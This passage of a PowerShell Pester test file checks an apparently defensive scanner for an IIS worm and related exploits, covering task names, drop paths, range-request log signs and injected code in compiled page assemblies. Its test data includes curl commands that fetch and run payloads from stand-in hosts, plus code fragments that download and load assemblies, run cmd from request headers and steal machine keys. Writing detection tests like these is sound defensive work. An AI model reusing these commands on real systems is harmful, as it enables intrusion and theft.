        @{ Name = 'conhoz.exe'; Hit = $true }            # WithSecure: started by the MyTaska task
        @{ Name = 'upsupx3.exe'; Hit = $true }           # WithSecure: creates that task
        @{ Name = 'cap.run-1a2b3c4d.ps1'; Hit = $true }  # WithSecure: first stage of the privilege escalation framework
        @{ Name = 'datacheck.js'; Hit = $true }          # Huntress update 9: restarted by the UpdateIntegrity task
        @{ Name = 'mcbuilder.exe'; Hit = $true }         # Huntress: the real Windows tool, copied to load the DLL
        @{ Name = 'mrmcoreR.dll'; Hit = $true }          # Huntress: the DLL it loads
        @{ Name = 'mrmcore.dll'; Hit = $false }
        @{ Name = 'mydatacheck.js'; Hit = $false }
        @{ Name = 'conhost.exe'; Hit = $false }
        @{ Name = 'cap.run-setup.ps1'; Hit = $false }
        @{ Name = 'n123456.txt'; Hit = $false }
        @{ Name = 'n123456789.txt'; Hit = $false }
        @{ Name = 'notes1234567.txt'; Hit = $false }
    ) {
        $Name -match $TempNameMediumRx | Should -Be $Hit
        $Name -match $TempNameRegex | Should -BeFalse
    }
    It 'looks on disk for every drop-path rule, not only in the name test' {
        $m = [regex]::Match($Source, '(?s)\$dropGlobs = (.+?)\r?\nforeach ')
        $m.Success | Should -BeTrue
        $globs = [regex]::Matches($m.Groups[1].Value, '"([^"]+)"') | ForEach-Object { $_.Groups[1].Value.Replace('$env:ProgramData', 'C:\ProgramData').Replace('$env:windir', 'C:\Windows').Replace('$env:SystemDrive', 'C:') }
        $examples = 'C:\ProgramData\DeviceHealth_0123456789', 'C:\Windows\SystemTemp\nemesis_url', 'C:\Windows\Temp\H_012abc',
            'C:\ProgramData\Microsoft\Windows\Caches\0123456789abcdef0123456789abcdef\pythonw.exe', 'C:\ProgramData\svcd\svcd.exe',
            'C:\ProgramData\windows-check-tools.exe', 'C:\ProgramData\wmca-1a2b3c4d', 'C:\Windows\Microsoft.NET\Framework\v3.5\dllhost.exe',
            'C:\ProgramData\Microsoft\Windows\fontdrvhost.exe', 'C:\Windows\Temp\nm', 'C:\Windows\Temp\nem-rat-staging-0123456789abcdef0123456789abcdef',
            'C:\Users\Public\Music\AppVShNotify.exe', 'C:\ProgramData\psl.exe', 'C:\ProgramData\mk.stdout', 'C:\ProgramData\MinerMonitor',
            'C:\Windows\Temp\win.exe'
        foreach ($r in $DropPathRules) {
            $ex = @($examples | Where-Object { $_ -match $r.Rx })
            $ex.Count | Should -BeGreaterThan 0 -Because "the rule $($r.Note) needs an example path here"
            @($globs | Where-Object { $ex[0] -like $_ }).Count | Should -BeGreaterThan 0 -Because "the scan must look at $($ex[0])"
        }
    }
    It 'lists the OneDriveSyncCore C2 and the two files of the possible Pikabot case (Huntress update 9)' {
        $IocDomains | Should -Contain 'gupdateonline.com'
        foreach ($h in '96464d68a41b787d7499302bf37ccaac511f8c144588e299ca782f26025c6f38', 'af80fcd4741a28c7505b0ca378ff8c9eb25dc869031b8b7a45c574271703a063') { $IocHashes.ContainsKey($h) | Should -BeTrue -Because $h }
    }
    It 'knows the wmca folder of the miner guard (Zscaler): <Path>' -ForEach @(
        @{ Path = 'C:\ProgramData\wmca-1a2b3c4d'; Hit = $true }
        @{ Path = 'C:\ProgramData\wmca-1a2b3c4d\nm-dog.bat'; Hit = $true }
        @{ Path = 'C:\ProgramData\wmca-vendor\app.log'; Hit = $false }
    ) {
        $r = Get-DropArtifact $Path
        [bool]$r | Should -Be $Hit
        if ($Hit) { $r.Sev | Should -Be 'Medium' }
    }
}

Describe 'Release 2.12.0: the Autohunt worm, IIS2Bleed and other first-hand reports' {
    It 'rates the task <Name> as <Sev>' -ForEach @(
        @{ Name = '\WinDefUpd'; Sev = 'High' }          # Microsoft, Beazley: the worm, every 30 minutes as SYSTEM
        @{ Name = '\WinDefUpdBoot'; Sev = 'High' }
        @{ Name = '\.NET Framework NGEN v3.5.30729.5420 HourlyUpdate dllhost.exe'; Sev = 'Medium' }   # Beazley
        @{ Name = '\WinUpdateZUJS3'; Sev = 'Medium' }   # FleetAgent V8, a random suffix (Field Effect cites others)
        @{ Name = '\WinComponentJVHZF'; Sev = 'Medium' }
        @{ Name = '\Microsoft\Windows\fontdrvhost'; Sev = 'Medium' }   # Fortgale, iis2shell
    ) {
        Get-IocTaskSeverity $Name | Should -Be $Sev
    }
    It 'does not take the task name <Name> for one of them' -ForEach @(
        @{ Name = '\WinDefUpdater' }
        @{ Name = '\Vendor HourlyUpdate' }
        @{ Name = '\HourlyUpdate' }
        @{ Name = '\WinUpdateCheck' }
        @{ Name = '\WinUpdatecheck' }
        @{ Name = '\WinComponentService' }
        @{ Name = '\Vendor\fontdrvhost' }
    ) {
        Get-IocTaskSeverity $Name | Should -BeNullOrEmpty
    }
    It 'recognises a FleetAgent name with a random suffix: <Name> is <Hit>' -ForEach @(
        @{ Name = 'WinUpdateE7RH'; Hit = $true }
        @{ Name = 'WinComponentJVHZF'; Hit = $true }
        @{ Name = 'WinUpdate'; Hit = $false }
        @{ Name = 'WinUpdateTool'; Hit = $false }
        @{ Name = 'WINUPDATEE7RH'; Hit = $false }
    ) {
        Test-FleetAgentName $Name | Should -Be $Hit
    }
    It 'finds a Windows program name outside the system folders: <Text>' -ForEach @(
        @{ Text = 'C:\Users\Public\MicrosoftEdgeUpdate\dllhost.exe'; Want = 'C:\Users\Public\MicrosoftEdgeUpdate\dllhost.exe' }
        @{ Text = 'cmd /c curl -s -o C:\Windows\Microsoft.NET\Framework\v3.5\dllhost.exe ftp://x&C:\Windows\Microsoft.NET\Framework\v3.5\dllhost.exe'; Want = 'C:\Windows\Microsoft.NET\Framework\v3.5\dllhost.exe' }
        @{ Text = '"C:\ProgramData\Microsoft\Windows\fontdrvhost.exe" --supervise'; Want = 'C:\ProgramData\Microsoft\Windows\fontdrvhost.exe' }
        @{ Text = '%APPDATA%\Microsoft\Windows\fontdrvhost.exe'; Want = '%APPDATA%\Microsoft\Windows\fontdrvhost.exe' }
        @{ Text = 'C:\Windows\System32\cmd.exe /c C:\Temp\dllhost.exe'; Want = 'C:\Temp\dllhost.exe' }
        @{ Text = 'C:\Windows\System32\dllhost.exe /Processid:{AB8902B4-09CA-4BB6-B78D-A8F59079A8D5}'; Want = $null }
        @{ Text = 'C:\WINDOWS\SysWOW64\DllHost.exe'; Want = $null }
        @{ Text = '%SystemRoot%\system32\fontdrvhost.exe'; Want = $null }
        @{ Text = '%windir%\System32\dllhost.exe /Processid:{0}'; Want = $null }
        @{ Text = 'C:\Windows\SyChpe32\dllhost.exe'; Want = $null }                       # Windows on ARM
        @{ Text = 'C:\Windows\WinSxS\amd64_microsoft-windows-com-surrogate_31bf3856ad364e35_10.0.26100.1_none_0\dllhost.exe'; Want = $null }
        @{ Text = '\\?\Volume{0}\Windows\System32\dllhost.exe'; Want = $null }            # a container's own Windows folder
        @{ Text = 'D:\layers\1\Files\Windows\System32\fontdrvhost.exe'; Want = $null }
        @{ Text = 'dllhost.exe /Processid:{0}'; Want = $null }                            # no folder: not known
        @{ Text = 'C:\Tools\mydllhost.exe'; Want = $null }
        @{ Text = ''; Want = $null }
    ) {
        Get-FakeSystemExe $Text | Should -Be $Want
    }
    It 'rates the running process name <Name> as <Sev>' -ForEach @(
        @{ Name = 'sihosts.exe'; Sev = 'High' }          # ESET, Microsoft, Field Effect; the Windows file is sihost.exe
        @{ Name = 'iisadmin.exe.exe'; Sev = 'High' }     # Microsoft: no Windows component has a double extension
        @{ Name = 'iis.exe'; Sev = 'Medium' }
        @{ Name = 'iisadmin.exe'; Sev = 'Medium' }
        @{ Name = 'dll.exe'; Sev = 'Medium' }
        @{ Name = 'sihost.exe'; Sev = $null }
        @{ Name = 'iisexpress.exe'; Sev = $null }
        @{ Name = 'inetinfo.exe'; Sev = $null }
    ) {
        Get-WormProcessSeverity $Name | Should -Be $Sev
    }
    It 'rates the Temp file <Name>: High <High>, Medium <Medium>' -ForEach @(
        @{ Name = 'iis.exe'; High = $true; Medium = $false }          # Beazley: %TEMP%\iis.exe
        @{ Name = 'iisadmin.exe'; High = $true; Medium = $false }
        @{ Name = 'iisadmin.exe.exe'; High = $true; Medium = $false }
        @{ Name = 'sihosts.exe'; High = $true; Medium = $false }
        @{ Name = 'dllhost.exe'; High = $true; Medium = $false }
        @{ Name = 'fontdrvhost.exe'; High = $true; Medium = $false }
        @{ Name = 'i.bat'; High = $false; Medium = $true }            # Guardz
        @{ Name = 'biont_status.log'; High = $false; Medium = $true } # Acronis TRU
        @{ Name = 'hwa_status.log'; High = $false; Medium = $true }
        @{ Name = 'iisexpress.exe'; High = $false; Medium = $false }
        @{ Name = 'iis.exe.config'; High = $false; Medium = $false }
        @{ Name = 'hi.bat'; High = $false; Medium = $false }
        @{ Name = 'status.log'; High = $false; Medium = $false }
    ) {
        $Name -match $TempNameRegex | Should -Be $High
        $Name -match $TempNameMediumRx | Should -Be $Medium
    }
    It 'knows the drop path <Path>: <Hit>' -ForEach @(
        @{ Path = 'C:\Windows\Microsoft.NET\Framework\v3.5\dllhost.exe'; Hit = $true }
        @{ Path = 'C:\Users\Public\MicrosoftEdgeUpdate\dllhost.exe'; Hit = $true }
        @{ Path = 'C:\ProgramData\Microsoft\Windows\fontdrvhost.exe'; Hit = $true }
        @{ Path = 'C:\Users\web\AppData\Roaming\Microsoft\Windows\fontdrvhost.exe'; Hit = $true }
        @{ Path = 'C:\Windows\Temp\nm'; Hit = $true }
        @{ Path = 'C:\Windows\System32\dllhost.exe'; Hit = $false }
        @{ Path = 'C:\Windows\System32\fontdrvhost.exe'; Hit = $false }
        @{ Path = 'C:\Windows\Temp\nmap'; Hit = $false }
    ) {
        $r = Get-DropArtifact $Path
        [bool]$r | Should -Be $Hit
        if ($Hit) { $r.Sev | Should -Be 'Medium' }
    }
    It 'rates the Defender name <Name> as <Sev> (<Label>)' -ForEach @(
        @{ Name = 'Worm:Win32/IISNemes.A'; Sev = 'High'; Label = 'CVE-2026-142748' }
        @{ Name = 'Exploit:Script/IISNemes.A!gen'; Sev = 'High'; Label = 'CVE-2026-142748' }
        @{ Name = 'Trojan:Win64/Convagent.DA!MTB'; Sev = 'High'; Label = 'Autohunt' }
        @{ Name = 'Trojan:Win64/Convagent.DB!MTB'; Sev = 'High'; Label = 'Autohunt' }
        @{ Name = 'Exploit:Win32/IISAuthBypass.A'; Sev = 'Medium'; Label = 'IIS' }
    ) {
        $r = Get-DefenderNameRating $Name
        $r.Sev | Should -Be $Sev
        $r.Label | Should -Match ([regex]::Escape($Label))
    }
    It 'does not rate the rest of the Convagent family: <Name>' -ForEach @(
        @{ Name = 'Trojan:Win32/Convagent.AB!MTB' }
        @{ Name = 'Trojan:Win64/Convagent.DC!MTB' }
    ) {
        (Get-DefenderNameRating $Name).Label | Should -BeNullOrEmpty
    }
    It 'rates a Defender exclusion that fits the worm: <Path> is <Hit>' -ForEach @(
        @{ Path = 'C:\Windows\Microsoft.NET\Framework\v3.5\dllhost.exe'; Hit = $true }
        @{ Path = 'iis.exe'; Hit = $true }
        @{ Path = 'C:\x\sihosts.exe'; Hit = $true }
        @{ Path = 'C:\Windows\System32\dllhost.exe'; Hit = $false }   # vendors ask for this one (COM+ applications)
        @{ Path = 'C:\Program Files\IIS Express\iisexpress.exe'; Hit = $false }
    ) {
        $Path -match $DefExclRx | Should -Be $Hit
    }
    It 'takes the worm command <Cmd> for an indicator: <Hit>' -ForEach @(
        @{ Cmd = 'schtasks /create /tn WinDefUpd /sc minute /mo 30'; Hit = $true }
        @{ Cmd = 'schtasks /run /tn WinDefUpdBoot'; Hit = $true }
        @{ Cmd = 'C:\x\sihosts.exe'; Hit = $true }
        @{ Cmd = 'curl http://host/sys/iis.exe'; Hit = $true }
        @{ Cmd = 'C:\Windows\System32\sihost.exe'; Hit = $false }
        @{ Cmd = 'C:\Vendor\WinDefUpdater.exe'; Hit = $false }
    ) {
        Test-CmdIoc $Cmd | Should -Be $Hit
    }
    It 'reports a start-option entry that stops a program: <Exe>, stack <Stack>, debugger <Dbg>' -ForEach @(
        @{ Exe = 'Agent.exe'; Stack = -2004318072; Dbg = $null; Hit = $true }       # 0x88888888 as a signed number, the way PowerShell returns a DWORD
        @{ Exe = 'Agent.exe'; Stack = [uint32]2290649224; Dbg = $null; Hit = $true }
        @{ Exe = 'Agent.exe'; Stack = 67108864; Dbg = $null; Hit = $true }
        @{ Exe = 'svchost.exe'; Stack = 32768; Dbg = $null; Hit = $false }          # in every Windows installation
        @{ Exe = 'Agent.exe'; Stack = 1048576; Dbg = $null; Hit = $false }
        @{ Exe = 'Agent.exe'; Stack = 'x'; Dbg = $null; Hit = $false }
        @{ Exe = 'Agent.exe'; Stack = $null; Dbg = $null; Hit = $false }
        @{ Exe = 'SynologyDrive.exe'; Stack = $null; Dbg = 'x.exe'; Hit = $true }
        @{ Exe = 'VendorBackupAgent.exe'; Stack = $null; Dbg = 'x.exe'; Hit = $true }
        @{ Exe = 'taskmgr.exe'; Stack = $null; Dbg = 'C:\Tools\procexp64.exe'; Hit = $false }   # Process Explorer does this
    ) {
        [bool](Get-StartBlock $Exe $Stack $Dbg) | Should -Be $Hit
    }
    It 'reports the request path <Url> (Field Effect): <Hit>' -ForEach @(
        @{ Url = ' /__nm_0a1b2c3d_4e5f6071.aspz - '; Hit = $true }
        @{ Url = ' /ClientWebServic/client.asmx - '; Hit = $true }
        @{ Url = ' /ClientWebService/client.asmx - '; Hit = $false }
        @{ Url = ' /__nm_test.aspx - '; Hit = $false }
    ) {
        $Url -match $LogPatterns['Exploit probe path (Field Effect)'].Rx | Should -Be $Hit
    }
    It 'says whether revision <Ubr> of build <Os> (server: <Server>) has the IIS2Bleed fix: <Has>' -ForEach @(
        @{ Os = 26100; Server = $true;  Ubr = 33822; Has = 'lacks' }
        @{ Os = 26100; Server = $true;  Ubr = 33917; Has = 'has' }     # December 8 hotpatch
        @{ Os = 26100; Server = $true;  Ubr = 34029; Has = 'has' }     # December 8 update
        @{ Os = 26200; Server = $false; Ubr = 10075; Has = 'lacks' }
        @{ Os = 26200; Server = $false; Ubr = 10185; Has = 'has' }
        @{ Os = 20348; Server = $true;  Ubr = 6015;  Has = 'lacks' }
        @{ Os = 20348; Server = $true;  Ubr = 6016;  Has = 'has' }
        @{ Os = 17763; Server = $true;  Ubr = 9622;  Has = 'lacks' }
        @{ Os = 19045; Server = $false; Ubr = 7940;  Has = 'has' }
        @{ Os = 28000; Server = $false; Ubr = 3778;  Has = 'lacks' }
        @{ Os = 14393; Server = $true;  Ubr = 9000;  Has = 'none' }    # Server 2016: Microsoft lists no fix row
    ) {
        $r = Get-OsPatchRow $Os $Ubr (Get-FixedOsRevision $Os $Server)
        $r.Severity | Should -Be 'Medium'   # none of these has the December 10 fix
        switch ($Has) {
            'lacks' { $r.Text | Should -BeLike '*also lacks the CVE-2026-145705 (IIS2Bleed) fix*exploit*' }
            'has'   { $r.Text | Should -BeLike '*has the CVE-2026-145705 (IIS2Bleed) fix*'; $r.Text | Should -Not -BeLike '*lacks*' }
            'none'  { $r.Text | Should -Not -BeLike '*145705*' }
        }
    }
    It 'no longer says that IIS2Bleed is not exploited' {
        foreach ($f in 'README.md', 'docs\IOCS.md') {
            $t = Get-Content -LiteralPath (Join-Path $PSScriptRoot "..\$f") -Raw -Encoding UTF8
            $t | Should -Not -Match 'MSRC: not exploited|still says it is not exploited' -Because $f
        }
    }
    It 'lists the worm of Microsoft''s update of 15 December' {
        foreach ($d in 'i.vietnam852.com', 'site.jiancai008.com', 'i.jiancai008.com', 'i.zhzy999.net', 'x.trustx.cc') { $IocDomains | Should -Contain $d }
        foreach ($ip in '103.169.206.73', '177.104.169.18') { $IocIPs | Should -Contain $ip; $SharedInfraIPs | Should -Not -Contain $ip }
        foreach ($h in '3915ffe2f8f9bf922b3c2932bc36567d3502eb3d4ea39c6227ebb178715e5647', '9a58148e4e1c76300bfb963558d0c8a66bee0a7f8a724ec91b6b3b05c0081b83',
            '31ded54b265bfca16fcf092de87066e39c57c492a80ad967b5d4cc21998c7ac3', '02c28d2dc4913434607a15947b93dc7c6185f7009f190bac8fc648e2d681fd41') { $IocHashes.ContainsKey($h) | Should -BeTrue -Because $h }
    }
    It 'does not list the legitimate services the worm uses' {
        foreach ($d in 'ipdeny.com', 'www.ipdeny.com', 'api.ipify.org') { $IocDomains | Should -Not -Contain $d }
    }
}

Describe 'Release 2.13.0: compiled exploit assemblies, NEMGUARD, IIS2Bleed ranges and other first-hand reports' {
    BeforeAll {
        # A stand-in for a compiled page assembly: MZ, padding, type names (ASCII) and a user string (UTF-16). An odd
        # ASCII length puts the UTF-16 part at an even offset, an even length at an odd one.
        function New-FakeAssembly([string]$Ascii = '', [string]$Utf16 = '', [int]$Pad = 64, [string]$Magic = 'MZ') {
            $b = New-Object System.Collections.Generic.List[byte]
            $b.AddRange([byte[]][Text.Encoding]::ASCII.GetBytes($Magic))
            $b.AddRange([byte[]](New-Object byte[] $Pad))
            $b.AddRange([byte[]][Text.Encoding]::ASCII.GetBytes($Ascii)); $b.Add(0)
            $b.AddRange([byte[]][Text.Encoding]::Unicode.GetBytes($Utf16))
            $b.AddRange([byte[]](New-Object byte[] 16))
            , $b.ToArray()
        }
        # ReversingLabs: ASP.NET copies the injected code into the compiled class name, punctuation as underscores, before the page path.
        $script:Carrier = 'windows_winsxs_x86_netfx4_aspnet_webadmin_b03f5f7f11d50a3a_4_0_9600_16384_none_1265bfaabed56d74_default_aspx'
        function New-ClassName([string]$Code) { "FastObjectFactory_app_web_feb7921b`0__ASP.___1___if_y_0_end_sub_shared_sub_new_$($Code)___end_sub_sub_x___ctrl___const_y_1__endif__lchqvwhg___$Carrier" }
        $script:LS2 = [string][char]0x2028
    }

    Context 'exploit code in a compiled page assembly (ReversingLabs, SentinelOne)' {
        It 'reads the kind of code from the class name: <Kind>' -ForEach @(
            @{ Kind = 'Sorry ransomware delivery'; Code = 'dim_r_httpcontext_current_request_headers__x_umkbsz___dim_d_new_system_net_webclient___downloaddata_r__system_reflection_assembly_load_d__createinstance__d' }
            @{ Kind = 'command execution'; Code = 'diagnostics_process_start_new_diagnostics_processstartinfo__cmd__httpcontext_current_request_headers__x_c___with___useshellexecute_false___waitforexit__' }
            @{ Kind = 'command execution'; Code = 'z_run_httpcontext_current_request__c___0_false_' }
            @{ Kind = 'command output read-back'; Code = 'r_write_system_io_file_readalltext_system_io_path_gettemppath______o___' }
            @{ Kind = 'secret or configuration theft'; Code = 'r_headers__x_marker___environment_getenvironmentvariable__aws_region__' }
            @{ Kind = 'secret or configuration theft'; Code = 'r_write_web_security_machinekey_encode_new_byte___222_173_190_239__2__' }
            @{ Kind = 'probe'; Code = 'r_headers__x_marker____hackedhacked_' }
        ) {
            $r = Get-AssemblyBreakout (New-FakeAssembly -Ascii (New-ClassName $Code))
            $r.Kind | Should -Be $Kind
            $r.Form | Should -Be 'class name'
            $r.Code | Should -BeLike '*shared sub new*'
            $r.Code | Should -Not -BeLike '*winsxs*'
            $r.Code | Should -Not -BeLike '*_*'
            $r.Code.Length | Should -BeLessOrEqual 300
        }
        It 'reads the page path the assembly keeps as a user string (<Case>)' -ForEach @(
            @{ Case = 'plain quote, even offset'; Ascii = 'x'; Quote = '"' }
            @{ Case = 'plain quote, odd offset'; Ascii = 'xy'; Quote = '"' }
            @{ Case = 'curly quote'; Ascii = 'x'; Quote = [string][char]0x201D }
        ) {
            $path = "/~/:$Quote,1)$LS2#If P=0 Then$LS2End Sub$LS2Shared Sub New$LS2Diagnostics.Process.Start(New Diagnostics.ProcessStartInfo(`"cmd`",HttpContext.Current.Request.Headers(`"X-C`")))"
            $r = Get-AssemblyBreakout (New-FakeAssembly -Ascii $Ascii -Utf16 $path)
            $r.Form | Should -Be 'stored page path'
            $r.Kind | Should -Be 'command execution'
            $r.Code | Should -BeLike '*Process.Start*'
        }
        It 'prefers the class name when both forms are present' {
            (Get-AssemblyBreakout (New-FakeAssembly -Ascii (New-ClassName 'r_headers__x_marker____hackedhacked_') -Utf16 "/~/:`",1)$LS2#If P=0")).Form | Should -Be 'class name'
        }
        It 'leaves alone <Case>' -ForEach @(
            @{ Case = 'a file without the MZ header'; Make = { New-FakeAssembly -Magic 'ZM' -Ascii (New-ClassName 'z_run_x') } }
            @{ Case = 'a file of 1 MB or more'; Make = { New-FakeAssembly -Pad 1MB -Ascii (New-ClassName 'z_run_x') } }
            @{ Case = 'the page path before the code'; Make = { New-FakeAssembly -Ascii "FastObjectFactory_app_web_x`0__ASP.$($Carrier)_end_sub_shared_sub_new_z_run_x" } }
            @{ Case = 'a class name without the page factory'; Make = { New-FakeAssembly -Ascii ((New-ClassName 'z_run_x').Replace('FastObjectFactory_app_web_', 'Factory_')) } }
            @{ Case = 'an ordinary page assembly'; Make = { New-FakeAssembly -Ascii "FastObjectFactory_app_web_feb7921b`0__ASP.default_aspx`0System.Web.UI.Page" -Utf16 '~/default.aspx' } }
            @{ Case = 'a stored path without a line break'; Make = { New-FakeAssembly -Ascii 'x' -Utf16 '/~/:",1) #If P=0' } }
            @{ Case = 'a line break without the directive closure'; Make = { New-FakeAssembly -Ascii 'x' -Utf16 "Hello$LS2#If P=0" } }
            @{ Case = 'an empty file'; Make = { [byte[]]@() } }
        ) {
            Get-AssemblyBreakout (& $Make) | Should -BeNullOrEmpty
        }
        It 'rates compile-cache code by the patch state when it was written: <State>' -ForEach @(
            @{ State = 'Unpatched'; Patch = { [pscustomobject]@{ Known = $true; Exposed = $true; InstalledOn = $null; ActiveFrom = $null } }; Sev = 'High'; Type = 'PotentialExecutionArtifact'; Conf = 'High'; Note = '*unpatched*' }
            @{ State = 'Patched'; Patch = { [pscustomobject]@{ Known = $true; Exposed = $false; InstalledOn = [datetime]'2026-12-09'; ActiveFrom = [datetime]'2026-12-09T12:00:00' } }; Sev = 'Medium'; Type = 'ExploitationAttempt'; Conf = 'Moderate'; Note = '*after the fix*' }
            @{ State = 'Unknown'; Patch = { $null }; Sev = 'Medium'; Type = 'ExploitationAttempt'; Conf = 'Moderate'; Note = '*not known*' }
        ) {
            $r = Get-CacheBreakoutRating ([datetime]'2026-12-15T10:00:00') (& $Patch)
            $r.Severity | Should -Be $Sev
            $r.EvidenceType | Should -Be $Type
            $r.Confidence | Should -Be $Conf
            $r.Note | Should -BeLike $Note
        }
        It 'finds the breakout in generated source for another WinSxS page (Lupovis, ReversingLabs)' {
            $q = [string][char]0x201C
            $vb = "#ExternalSource(`"C:\Windows\WinSxS\amd64_microsoft-windows-rdweb_31bf\console.aspx`",1)`r`n" +
                "Dim x = ${q}a${q},1)$LS2#If P=0`r`nEnd Sub`r`nShared Sub New`r`nDim r=HttpContext.Current.Response`r`n" +
                "r.Headers(${q}X-Other${q})=${q}1${q}`r`nr.End`r`nEnd Sub`r`nSub R(__ctrl)`r`n#Const P=1`r`n#EndIf"
            Test-BreakoutSource ([Text.Encoding]::UTF8.GetBytes($vb)) | Should -BeTrue
            Test-BreakoutSource ([Text.Encoding]::UTF8.GetBytes($vb.Replace('Windows\WinSxS\', 'inetpub\'))) | Should -BeFalse
        }
    }

    Context 'registry hive copies (SentinelOne, Lupovis)' {
        It 'recognises a hive by its header and size: <Case>' -ForEach @(
            @{ Case = 'a hive'; Magic = 'regf'; Size = 8192; Hit = $true }
            @{ Case = 'too small'; Magic = 'regf'; Size = 4096; Hit = $false }
            @{ Case = 'another header'; Magic = 'MZxx'; Size = 8192; Hit = $false }
            @{ Case = 'the header in capitals'; Magic = 'REGF'; Size = 8192; Hit = $false }
        ) {
            $p = Join-Path $TestDrive ('h{0}.txt' -f [guid]::NewGuid().ToString('N'))
            $b = New-Object byte[] $Size; [Text.Encoding]::ASCII.GetBytes($Magic).CopyTo($b, 0)
            [IO.File]::WriteAllBytes($p, $b)
            Test-RegistryHiveFile $p | Should -Be $Hit
        }
        It 'returns false for a file that is not there' { Test-RegistryHiveFile (Join-Path $TestDrive 'none.hiv') | Should -BeFalse }
    }

    Context 'NEMGUARD self-check (OffSec, SentinelOne)' {
        It 'NEM-HTTP-012 fires only for a request from the server itself: <Case>' -ForEach @(
            @{ Case = 'loopback'; Client = '127.0.0.1'; Server = '10.0.0.5'; Proxy = ''; Ua = 'nemesiis-local-guard/1.0'; Hit = $true }
            @{ Case = 'IPv6 loopback'; Client = '::1'; Server = '10.0.0.5'; Proxy = ''; Ua = 'nemesiis-local-guard'; Hit = $true }
            @{ Case = 'its own address'; Client = '10.0.0.5'; Server = '10.0.0.5'; Proxy = ''; Ua = 'nemesiis-local-guard'; Hit = $true }
            @{ Case = 'another address'; Client = '203.0.113.9'; Server = '10.0.0.5'; Proxy = ''; Ua = 'nemesiis-local-guard'; Hit = $false }
            @{ Case = 'a client behind a proxy'; Client = '203.0.113.9'; Server = '10.0.0.5'; Proxy = '127.0.0.1'; Ua = 'nemesiis-local-guard'; Hit = $false }
            @{ Case = 'no address logged'; Client = ''; Server = ''; Proxy = ''; Ua = 'nemesiis-local-guard'; Hit = $false }
            @{ Case = 'another user agent'; Client = '127.0.0.1'; Server = '10.0.0.5'; Proxy = ''; Ua = 'Mozilla/5.0'; Hit = $false }
        ) {
            $rec = [pscustomobject]@{ UriStem = '/'; UriQuery = ''; UserAgent = $Ua; HttpStatus = '200'; ClientIp = $Client; ServerIp = $Server; ProxyIp = $Proxy }
            (@((Invoke-NemRules $rec).RuleId) -contains 'NEM-HTTP-012') | Should -Be $Hit
        }
        It 'reports the self-check in a log as High post-exploitation activity' {
            $Captured.Clear()
            $p = Join-Path $TestDrive 'guard.log'
            Set-Content -LiteralPath $p -Value @('#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip cs(User-Agent) sc-status sc-substatus sc-win32-status time-taken',
                '2026-12-16 03:00:00 10.0.0.5 GET / - 80 127.0.0.1 nemesiis-local-guard/1.0 200 0 0 5')
            Invoke-IisLogScan -Files @(Get-Item -LiteralPath $p) -Since ([datetime]'2026-01-01') -Staged @() | Out-Null
            $hit = @($Captured | Where-Object RuleId -eq 'NEM-HTTP-012')
            $hit.Count | Should -Be 1
            $hit[0].Severity | Should -Be 'High'
            $hit[0].EvidenceType | Should -Be 'PostExploitationActivity'
        }
    }

    Context 'IIS2Bleed range requests (Lupovis, Elastic)' {
        BeforeAll {
            $script:RangeHdr = '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip cs(User-Agent) cs(Range) sc-status sc-substatus sc-win32-status time-taken'
            function New-RangeLog([string[]]$Lines, [string]$Hdr = $RangeHdr) {
                $p = Join-Path $TestDrive ('range{0}.log' -f [guid]::NewGuid().ToString('N'))
                Set-Content -LiteralPath $p -Value (@($Hdr) + $Lines)
                Get-Item -LiteralPath $p
            }
        }
        BeforeEach { $Captured.Clear() }
        It 'reads the sign of <Case>' -ForEach @(
            @{ Case = 'two open-ended ranges answered 206'; Range = 'bytes=1150-,4096-'; Status = '206'; Ua = 'Mozilla/5.0'; Want = 'two open-ended*' }
            @{ Case = 'a space logged as +'; Range = 'bytes=1150-,+4096-'; Status = '206'; Ua = ''; Want = 'two open-ended*' }
            @{ Case = 'a third range'; Range = 'bytes=0-,256-,4096-'; Status = '206'; Ua = ''; Want = 'two open-ended*' }
            @{ Case = 'the toolkit over-read'; Range = 'bytes=0-15,+999999999-'; Status = '206'; Ua = ''; Want = '*toolkit*' }
            @{ Case = 'the audit tool'; Range = ''; Status = '200'; Ua = 'iis2bleed-audit/2.0'; Want = '*user agent*' }
            @{ Case = 'open-ended ranges not answered 206'; Range = 'bytes=1150-,4096-'; Status = '416'; Ua = ''; Want = $null }
            @{ Case = 'closed ranges'; Range = 'bytes=0-64,1000000000-1000000064'; Status = '206'; Ua = ''; Want = $null }
            @{ Case = 'one open-ended range'; Range = 'bytes=4096-'; Status = '206'; Ua = ''; Want = $null }
            @{ Case = 'two closed ranges'; Range = 'bytes=0-15,16-31'; Status = '206'; Ua = ''; Want = $null }
            @{ Case = 'nothing'; Range = ''; Status = '200'; Ua = 'Mozilla/5.0'; Want = $null }
        ) {
            $s = Get-Iis2BleedSign ([pscustomobject]@{ RangeHeader = $Range; HttpStatus = $Status; UserAgent = $Ua })
            if ($Want) { $s | Should -BeLike $Want } else { $s | Should -BeNullOrEmpty }
        }
        It 'reports one row per client and sign under NEM-HTTP-009, and counts no NemesIIS attempt' {
            $script:LogAttempts = 0; $script:FirstAttemptUtc = $null
            $f = New-RangeLog @(
                '2026-12-10 10:00:00 10.0.0.5 GET /iisstart.png - 443 203.0.113.9 Mozilla/5.0 bytes=1150-,4096- 206 0 0 3'
                '2026-12-10 10:00:01 10.0.0.5 GET /iisstart.png - 443 203.0.113.9 Mozilla/5.0 bytes=1150-,256- 206 0 0 3'
                '2026-12-10 10:00:02 10.0.0.5 GET /iisstart.png - 443 198.51.100.7 iis2bleed-audit/2.0 - 200 0 0 3')
            Invoke-IisLogScan -Files @($f) -Since ([datetime]'2026-01-01') -Staged @() | Out-Null
            $rows = @($Captured | Where-Object { $_.RuleId -eq 'NEM-HTTP-009' -and $_.Severity -eq 'Medium' })
            $rows.Count | Should -Be 2
            foreach ($r in $rows) {
                $r.Check | Should -BeLike 'IIS rule NEM-HTTP-009*'
                $r.EvidenceType | Should -Be 'ExploitationAttempt'
                Test-ProbeRow $r | Should -BeFalse
            }
            @($rows | Where-Object Detail -like '203.0.113.9*2 request(s)*').Count | Should -Be 1
            $script:LogAttempts | Should -Be 0
        }
        It 'reads the Range value from a custom field that the IIS config names' {
            $xml = [xml]'<configuration><system.applicationHost><sites><siteDefaults><logFile><customFields>
                <add logFieldName="RangeHdr" sourceName="Range" sourceType="RequestHeader" />
                </customFields></logFile></siteDefaults></sites></system.applicationHost></configuration>'
            $saved = $script:ConfigLogFields
            try {
                $script:ConfigLogFields = Get-CustomLogFields $xml
